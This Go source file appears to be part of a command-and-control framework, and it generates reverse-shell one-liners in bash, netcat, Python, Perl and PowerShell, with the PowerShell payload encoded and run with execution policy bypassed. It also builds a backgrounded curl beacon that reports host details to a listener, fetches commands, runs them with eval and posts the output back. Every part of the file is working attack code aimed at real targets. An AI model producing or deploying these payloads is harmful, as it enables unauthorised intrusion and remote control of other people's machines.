package c2

import (
	"fmt"
	"strings"
)

// OnelinerKind selects the one-liner payload language/form. These target the
// tcp_reverse listener's classic shell mode: no binary needed on the target,
// just the interpreter the flavor relies on.
type OnelinerKind string

const (
	OnelinerBash       OnelinerKind = "bash"       // bash /dev/tcp reverse
	OnelinerNc         OnelinerKind = "nc"         // netcat -e
	OnelinerNcMkfifo   OnelinerKind = "nc_mkfifo"  // mkfifo two-way (nc without -e)
	OnelinerPython     OnelinerKind = "python"     // python socket + pty
	OnelinerPerl       OnelinerKind = "perl"       // perl socket
	OnelinerPowerShell OnelinerKind = "powershell" // PowerShell TCP client (IEX style)
	OnelinerCurl       OnelinerKind = "curl_http"  // curl polling beacon (HTTP listener, no binary)
)

// AllOnelinerKinds lists every supported kind (schema enums / validation).
func AllOnelinerKinds() []OnelinerKind {
	return []OnelinerKind{
		OnelinerBash, OnelinerNc, OnelinerNcMkfifo,
		OnelinerPython, OnelinerPerl, OnelinerPowerShell,
		OnelinerCurl,
	}
}

// IsValidOnelinerKind reports whether k names a supported kind.
func IsValidOnelinerKind(k string) bool {
	k = strings.ToLower(strings.TrimSpace(k))
	for _, kind := range AllOnelinerKinds() {
		if string(kind) == k {
			return true
		}
	}
	return false
}

// OnelinerInput is the generation payload.
type OnelinerInput struct {
	Kind         OnelinerKind
	Host         string // callback address (IP/hostname) the target dials
	Port         int    // listener port
	HTTPBaseURL  string // full base URL for curl_http (overrides Host/Port)
	ImplantToken string // HTTP listener auth token
}

// GenerateOneliner renders a single-line payload. Quoting hazards are avoided
// by base64/URL wrapping wherever nesting would bite.
func GenerateOneliner(in OnelinerInput) (string, error) {
	host := strings.TrimSpace(in.Host)
	switch in.Kind {
	case OnelinerBash:
		if err := tcpDialArgs(host, in.Port); err != nil {
			return "", err
		}
		// wrapped in bash -c so zsh/sh parents still work: /dev/tcp is a
		// bash-only pseudo-device interpreted by the bash process itself
		return fmt.Sprintf(`bash -c 'bash -i >& /dev/tcp/%s/%d 0>&1'`, host, in.Port), nil

	case OnelinerNc:
		if err := tcpDialArgs(host, in.Port); err != nil {
			return "", err
		}
		return fmt.Sprintf(`nc -e /bin/sh %s %d`, host, in.Port), nil

	case OnelinerNcMkfifo:
		// two-way via mkfifo — works with nc flavors lacking -e
		return fmt.Sprintf(
			`rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc %s %d >/tmp/f`,
			host, in.Port,
		), nil

	case OnelinerPython:
		// python -c quoting is a minefield: ship the payload base64-decoded
		py := fmt.Sprintf(
			`import socket,os,pty;s=socket.socket();s.connect(("%s",%d));[os.dup2(s.fileno(),x) for x in (0,1,2)];pty.spawn("/bin/sh")`,
			host, in.Port,
		)
		return fmt.Sprintf(
			`python3 -c "import base64,sys;exec(base64.b64decode('%s').decode())"`,
			b64StdEncode(py),
		), nil

	case OnelinerPerl:
		if err := tcpDialArgs(host, in.Port); err != nil {
			return "", err
		}
		return fmt.Sprintf(
			`perl -e 'use Socket;$i="%s";$p=%d;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'`,
			host, in.Port,
		), nil

	case OnelinerPowerShell:
		ps := fmt.Sprintf(
			`$c=New-Object System.Net.Sockets.TcpClient('%s',%d);$s=$c.GetStream();[byte[]]$b=0..65535|%%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($b,0,$i);$o=(iex $d 2>&1|Out-String);$o2=$o+'PS '+(pwd).Path+'> ';$by=([text.encoding]::ASCII).GetBytes($o2);$s.Write($by,0,$by.Length);$s.Flush()};$c.Close()`,
			host, in.Port,
		)
		return fmt.Sprintf(
			`powershell -NoProfile -ExecutionPolicy Bypass -EncodedCommand %s`,
			utf16LEBase64(ps),
		), nil
	case OnelinerCurl:
		base := strings.TrimSpace(in.HTTPBaseURL)
		if base == "" {
			if err := tcpDialArgs(host, in.Port); err != nil {
				return "", err
			}
			base = fmt.Sprintf("http://%s:%d", host, in.Port)
		}
		if strings.TrimSpace(in.ImplantToken) == "" {
			return "", fmt.Errorf("implant_token is required for curl_http")
		}
		// A complete polling beacon in one line of bash: check_in → pull tasks
		// (line protocol) → eval + capture → POST base64 result → honor
		// next_sleep. No jq, no python, no second binary — curl + coreutils
		// only, and zero single quotes inside (it rides in bash -c '...').
		// Escaping rule inside the double-quoted script text: a JSON quote is
		// written \" (bash keeps it in the string); \\ before ( or 1 stays a
		// literal backslash for sed. Never \\" — that closes the bash string.
		return fmt.Sprintf(`bash -c 'H="X-Implant-Token: %s";URL="%s";`+
			`ST=$(head -c32 /dev/urandom 2>/dev/null|od -An -tx1|tr -d " \\n");`+
			`[ -n "$ST" ]||ST=anonymous$$;`+
			`HN=$(hostname 2>/dev/null||echo unknown);UN=$(whoami 2>/dev/null||echo unknown);`+
			`OS=$(uname -s 2>/dev/null||echo unknown);AR=$(uname -m 2>/dev/null||echo unknown);`+
			`SID="";SL=5;`+
			`b64w(){ (base64 -w0 "$1" 2>/dev/null||base64 "$1" 2>/dev/null||base64 < "$1")|tr -d "\\n"; };`+
			`while :;do `+
			`if [ -z "$SID" ];then `+
			`BODY="{\"uuid\":\"\",\"hostname\":\"$HN\",\"username\":\"$UN\",\"os\":\"$OS\",\"arch\":\"$AR\",\"pid\":$$}";`+
			`R=$(curl -fsS -m 15 -H "$H" -H "X-Session-Token: $ST" -H "Content-Type: application/json" -X POST "$URL/check_in" -d "$BODY" 2>/dev/null)||{ sleep 10;continue; };`+
			`SID=$(printf %%s "$R"|sed -n "s/.*\"session_id\":\"\([^\"]*\)\".*/\\1/p"|head -1);`+
			`SL=$(printf %%s "$R"|sed -n "s/.*\"next_sleep\":\([0-9][0-9]*\).*/\\1/p"|head -1);`+
			`case "$SL" in *[!0-9]*|"")SL=5;; esac;[ "$SL" -lt 5 ]&&SL=5;[ "$SL" -gt 300 ]&&SL=300;`+
			`[ -n "$SID" ]||{ sleep 10;continue; };`+
			`fi;`+
			`T=$(curl -fsS -m 15 -H "$H" -H "X-Session-Token: $ST" -H "Accept: application/json" "$URL/tasks?session_id=$SID" 2>/dev/null)||{ sleep 5;continue; };`+
			`while IFS="|" read -r TID TT TP TC;do `+
			`[ -n "$TID" ]||continue;`+
			`case "$TT" in `+
			`exec|shell)`+
			`CMD=$(printf %%s "$TC"|base64 -d 2>/dev/null);`+
			`[ -n "$CMD" ]||CMD=$(printf %%s "$TP"|base64 -d 2>/dev/null|sed -n "s/.*\"command\": \"\(.*\)\".*/\\1/p");`+
			`OUT=$(eval "$CMD" 2>&1);RC=$?;`+
			`TMP=$(mktemp 2>/dev/null||echo /tmp/.c2o$$);printf %%s "$OUT">"$TMP";`+
			`OB=$(b64w "$TMP");rm -f "$TMP" 2>/dev/null;`+
			`if [ $RC -eq 0 ];then OK=true;else OK=false;fi;`+
			`curl -fsS -m 30 -H "$H" -H "X-Session-Token: $ST" -H "Content-Type: application/json" -X POST "$URL/result" `+
			`-d "{\"task_id\":\"$TID\",\"success\":$OK,\"output_b64\":\"$OB\",\"started_at\":0,\"ended_at\":0}" >/dev/null 2>&1;;`+
			`exit)`+
			`curl -fsS -m 10 -H "$H" -H "X-Session-Token: $ST" -H "Content-Type: application/json" -X POST "$URL/result" `+
			`-d "{\"task_id\":\"$TID\",\"success\":true,\"output\":\"bye\",\"started_at\":0,\"ended_at\":0}" >/dev/null 2>&1;`+
			`exit 0;;`+
			`esac;`+
			`done <<C2EOF
$T
C2EOF
`+
			`sleep "$SL";`+
			`done' &`,
			in.ImplantToken, strings.TrimRight(base, "/")), nil
	}
	return "", fmt.Errorf("unsupported oneliner kind: %s", in.Kind)
}

// tcpDialArgs validates the host/port pair the TCP one-liners dial.
func tcpDialArgs(host string, port int) error {
	if err := ValidateBeaconDialHost(host); err != nil {
		return err
	}
	return SafeBindPort(port)
}
